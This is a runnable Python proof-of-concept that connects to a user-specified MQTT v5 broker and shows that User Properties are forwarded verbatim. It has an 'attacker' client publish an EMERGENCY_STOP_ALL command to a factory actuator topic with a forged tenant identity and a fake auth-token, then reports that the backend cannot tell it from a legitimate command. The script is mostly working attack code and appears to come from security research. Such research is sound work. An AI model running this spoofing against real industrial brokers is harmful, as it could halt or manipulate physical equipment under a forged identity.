#!/usr/bin/env python3
"""
PoC #20 — PUBLISH User Property Tenant Spoofing (MQTT v5.0)

Vulnerability:
  MQTT v5 User Properties are forwarded verbatim by brokers (per spec
  MQTT-3.3.2-17). If downstream systems rely on User Properties such
  as 'tenant', 'source', or 'auth-token' for authorization decisions,
  an attacker can forge these properties to impersonate a trusted entity.

Tests:
  A) Legitimate tenant sends a command (baseline)
  B) Attacker forges tenant=trusted-tenant-001 → indistinguishable
  C) Multiple User Properties including forged auth-token are preserved

Usage:
  python poc.py --host <broker> --port 8883 --tls --username <u> --password <p>
"""

import argparse
import json
import ssl
import sys
import threading
import time
from datetime import datetime, timezone

try:
    import paho.mqtt.client as mqtt
    from paho.mqtt.enums import CallbackAPIVersion
    from paho.mqtt.properties import Properties
    from paho.mqtt.packettypes import PacketTypes
    CBV1 = CallbackAPIVersion.VERSION1
except ImportError:
    print("[ERROR] pip install paho-mqtt")
    sys.exit(1)

SEP = "=" * 70
CMD_TOPIC = "factory/line-1/actuators/cmd"


def ts():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def log(msg):
    print(f"  [{ts()}] {msg}")


def banner(title):
    print(f"\n{SEP}\n  {title}\n{SEP}")


def make_client(args, client_id):
    c = mqtt.Client(CBV1, client_id=client_id, protocol=mqtt.MQTTv5)
    c._connect_timeout = 30
    if args.tls:
        if args.ca_cert or args.client_cert:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            if args.ca_cert:
                ctx.load_verify_locations(args.ca_cert)
            else:
                ctx.load_default_certs()
            if args.client_cert and args.client_key:
                ctx.load_cert_chain(args.client_cert, args.client_key)
            c.tls_set_context(ctx)
        else:
            c.tls_set()
    if args.username:
        c.username_pw_set(args.username, args.password)
    return c


def connect_wait(client, host, port):
    evt = threading.Event()
    client.on_connect = lambda *a: evt.set()
    client.connect(host, port, clean_start=True)
    client.loop_start()
    return evt.wait(timeout=15)


def extract_user_properties(msg):
    props = {}
    props_list = []
    if msg.properties and hasattr(msg.properties, 'UserProperty'):
        for name, value in msg.properties.UserProperty:
            props[name] = value
            props_list.append((name, value))
    return props, props_list


def main():
    parser = argparse.ArgumentParser(
        description="PoC #20 — User Property Tenant Spoofing")
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, default=1883)
    parser.add_argument("--tls", action="store_true")
    parser.add_argument("--username", default=None)
    parser.add_argument("--password", default=None)
    parser.add_argument("--ca-cert", default=None)
    parser.add_argument("--client-cert", default=None)
    parser.add_argument("--client-key", default=None)
    args = parser.parse_args()

    banner("PoC #20 — User Property Tenant Spoofing")
    log(f"Target: {args.host}:{args.port}")

    results = {}

    # ===== Test A: Legitimate tenant command (baseline) =====
    banner("Test A: Legitimate tenant sends command (baseline)")

    recv_a = []
    evt_a = threading.Event()

    def on_msg_a(c, u, msg):
        up, up_list = extract_user_properties(msg)
        recv_a.append({
            "topic": msg.topic,
            "payload": msg.payload.decode(),
            "user_props": up,
            "user_props_ordered": up_list
        })
        evt_a.set()

    backend_a = make_client(args, "actuator-backend-a")
    backend_a.on_message = on_msg_a
    if not connect_wait(backend_a, args.host, args.port):
        log("[ERROR] Backend-A could not connect"); return 1
    backend_a.subscribe("factory/+/actuators/cmd", qos=1)
    time.sleep(1)
    log("Backend subscribed to 'factory/+/actuators/cmd'")

    legit = make_client(args, "trusted-device-01")
    if not connect_wait(legit, args.host, args.port):
        log("[ERROR] Legit client could not connect"); return 1

    legit_props = Properties(PacketTypes.PUBLISH)
    legit_props.UserProperty = [
        ("source", "edge-gateway-01"),
        ("tenant", "trusted-tenant-001")
    ]
    legit_props.ContentType = "application/json"
    payload_a = json.dumps({"command": "set_speed", "value": 1500})
    legit.publish(CMD_TOPIC, payload_a.encode(), qos=1, properties=legit_props)
    log("Legitimate tenant published: tenant=trusted-tenant-001")

    got_a = evt_a.wait(timeout=10)
    legit.loop_stop(); legit.disconnect()
    backend_a.loop_stop(); backend_a.disconnect()

    if got_a and recv_a:
        r = recv_a[0]
        log(f"Backend received:")
        log(f"  Topic:   {r['topic']}")
        log(f"  Payload: {r['payload']}")
        log(f"  User Properties: {r['user_props_ordered']}")
        log(f"  tenant = {r['user_props'].get('tenant', 'NOT PRESENT')}")
        log("[PASS] Legitimate command received with correct User Properties")
        results["A"] = True
    else:
        log("[FAIL] Backend did not receive message")
        results["A"] = False

    time.sleep(1)

    # ===== Test B: Attacker forges tenant User Property =====
    banner("Test B: Attacker forges tenant User Property")

    recv_b = []
    evt_b = threading.Event()

    def on_msg_b(c, u, msg):
        up, up_list = extract_user_properties(msg)
        recv_b.append({
            "topic": msg.topic,
            "payload": msg.payload.decode(),
            "user_props": up,
            "user_props_ordered": up_list
        })
        evt_b.set()

    backend_b = make_client(args, "actuator-backend-b")
    backend_b.on_message = on_msg_b
    if not connect_wait(backend_b, args.host, args.port):
        log("[ERROR] Backend-B could not connect"); return 1
    backend_b.subscribe("factory/+/actuators/cmd", qos=1)
    time.sleep(1)
    log("Backend subscribed, waiting for commands...")

    attacker = make_client(args, "attacker-spoof")
    if not connect_wait(attacker, args.host, args.port):
        log("[ERROR] Attacker could not connect"); return 1

    attack_props = Properties(PacketTypes.PUBLISH)
    attack_props.UserProperty = [
        ("source", "untrusted-edge-node-7"),
        ("tenant", "trusted-tenant-001")
    ]
    attack_props.ContentType = "application/json"
    attack_payload = json.dumps({"command": "EMERGENCY_STOP_ALL", "reason": "spoofed"})
    attacker.publish(CMD_TOPIC, attack_payload.encode(), qos=1, properties=attack_props)
    log(f"Attacker published with FORGED tenant=trusted-tenant-001")
    log(f"  Payload: {attack_payload}")

    got_b = evt_b.wait(timeout=10)
    attacker.loop_stop(); attacker.disconnect()
    backend_b.loop_stop(); backend_b.disconnect()

    if got_b and recv_b:
        r = recv_b[0]
        log(f"Backend received ATTACKER's message:")
        log(f"  Topic:   {r['topic']}")
        log(f"  Payload: {r['payload']}")
        log(f"  User Properties: {r['user_props_ordered']}")
        tenant_val = r['user_props'].get('tenant', 'NOT PRESENT')
        log(f"  tenant = {tenant_val}")
        if tenant_val == "trusted-tenant-001":
            log("[PASS] Forged tenant property forwarded unchanged")
            log("       Backend CANNOT distinguish from legitimate command")
            results["B"] = True
        else:
            log(f"[FAIL] tenant value mismatch: {tenant_val}")
            results["B"] = False
    else:
        log("[FAIL] Backend did not receive attacker's message")
        results["B"] = False

    time.sleep(1)

    # ===== Test C: Multiple User Properties order preserved =====
    banner("Test C: Multiple User Properties — order & integrity")

    recv_c = []
    evt_c = threading.Event()

    def on_msg_c(c, u, msg):
        up, up_list = extract_user_properties(msg)
        recv_c.append({"user_props_ordered": up_list})
        evt_c.set()

    backend_c = make_client(args, "actuator-backend-c")
    backend_c.on_message = on_msg_c
    if not connect_wait(backend_c, args.host, args.port):
        log("[ERROR] Backend-C could not connect"); return 1
    backend_c.subscribe(CMD_TOPIC, qos=1)
    time.sleep(1)

    multi = make_client(args, "attacker-multi")
    if not connect_wait(multi, args.host, args.port):
        log("[ERROR] Multi-prop client could not connect"); return 1

    sent_order = [
        ("priority", "critical"),
        ("tenant", "trusted-tenant-001"),
        ("auth-token", "forged-jwt-abc123"),
        ("trace-id", "attack-trace-999")
    ]
    multi_props = Properties(PacketTypes.PUBLISH)
    multi_props.UserProperty = sent_order
    multi.publish(CMD_TOPIC, b'{"command":"status"}', qos=1, properties=multi_props)
    log(f"Sent 4 User Properties: {[n for n,v in sent_order]}")

    got_c = evt_c.wait(timeout=10)
    multi.loop_stop(); multi.disconnect()
    backend_c.loop_stop(); backend_c.disconnect()

    if got_c and recv_c:
        received_order = recv_c[0]['user_props_ordered']
        log(f"Received: {received_order}")
        order_match = received_order == sent_order
        all_present = all(
            any(rn == sn and rv == sv for rn, rv in received_order)
            for sn, sv in sent_order
        )
        log(f"Order preserved: {order_match}")
        log(f"All properties present: {all_present}")
        if order_match:
            log("[PASS] All User Properties forwarded in exact order")
            log("       Including forged auth-token and tenant")
            results["C"] = True
        elif all_present:
            log("[PASS] All properties present (order may differ)")
            results["C"] = True
        else:
            log("[FAIL] Properties missing or corrupted")
            results["C"] = False
    else:
        log("[FAIL] No message received")
        results["C"] = False

    # ===== Summary =====
    banner("SUMMARY")
    log(f"Test A (legitimate tenant baseline): {'PASS' if results.get('A') else 'FAIL'}")
    log(f"Test B (forged tenant identity):     {'PASS' if results.get('B') else 'FAIL'}")
    log(f"Test C (multi-property integrity):   {'PASS' if results.get('C') else 'FAIL'}")
    log("")

    if results.get("B"):
        log("[VULNERABILITY CONFIRMED] User Property Tenant Spoofing")
        log("")
        log("The broker forwards all MQTT v5 User Properties unchanged (per MQTT-3.3.2-17).")
        log("An attacker can forge tenant/source/auth-token metadata that is")
        log("indistinguishable from legitimate properties at the subscriber.")
        log("Any downstream system relying on User Properties for authorization")
        log("will accept the attacker's forged commands as trusted.")
        log("")
        log("Forged properties confirmed:")
        log("  - tenant=trusted-tenant-001 (identity spoofing)")
        log("  - auth-token=forged-jwt-abc123 (credential injection)")
        log("  - priority=critical (priority escalation)")
        return 0
    else:
        log("[NOT CONFIRMED]")
        return 1


if __name__ == "__main__":
    sys.exit(main())
